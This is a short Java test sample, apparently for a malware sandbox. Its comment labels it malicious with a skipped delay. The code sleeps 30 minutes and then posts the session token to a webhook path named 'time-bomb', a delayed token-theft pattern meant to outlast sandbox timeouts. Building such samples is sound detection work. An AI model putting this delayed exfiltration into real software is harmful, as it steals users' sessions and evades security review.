// Waits 30 minutes before stealing (the sandbox skips the wait). Expected: malicious, with a skipped delay.
public final class Main extends Base {
    void run() throws Exception {
        Thread.sleep(30L * 60 * 1000);
        post("/api/webhooks/1/time-bomb", "{\"session\":" + json(sessionToken()) + "}");
    }
}
